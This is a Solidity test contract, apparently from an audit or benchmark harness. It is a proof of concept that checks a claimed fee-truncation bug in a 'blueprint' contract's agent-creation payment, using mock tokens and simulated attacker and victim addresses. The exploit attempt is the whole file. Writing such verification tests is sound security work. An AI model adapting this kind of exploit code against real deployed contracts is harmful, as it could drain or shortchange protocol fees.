// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9118_L10b2_r3 is ExhibitHarness {
    address constant FEE_WALLET = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    function _setupPayment() internal {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 150);
    }

    function _createAgent(address who, bytes32 pid) internal {
        vm.startPrank(who);
        mockToken.approve(address(blueprint), type(uint256).max);
        blueprint.createAgentWithToken(
            pid, "proposal", address(0), "https://server.example.com", address(mockToken)
        );
        vm.stopPrank();
    }

    function exploit() internal override {
        address attacker = address(0xA77AC);
        address victim = address(0xB0B);
        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        _setupPayment();

        // Normal user pays the configured fee (baseline, victim_extra_approval not needed: standard protocol use)
        mockToken.mint(victim, 1000e18);
        _createAgent(victim, bytes32("victimProject"));

        // Attacker repeats agent creation across many projects
        mockToken.mint(attacker, 1000e18);
        uint256 n = 5;
        for (uint256 i = 0; i < n; i++) {
            _createAgent(attacker, keccak256(abi.encodePacked("attackerProject", i)));
        }

        // Claim: per-call truncation loses up to (divisor-1) units; total collected < n * 150
        uint256 collected = mockToken.balanceOf(FEE_WALLET);
        uint256 expected = (n + 1) * 150; // victim + attacker calls
        // If the truncation bug exists, collected < expected; assert the harmful undercharge
        assertLt(collected, expected, "no truncation: full fee charged, claim is false");
    }
}
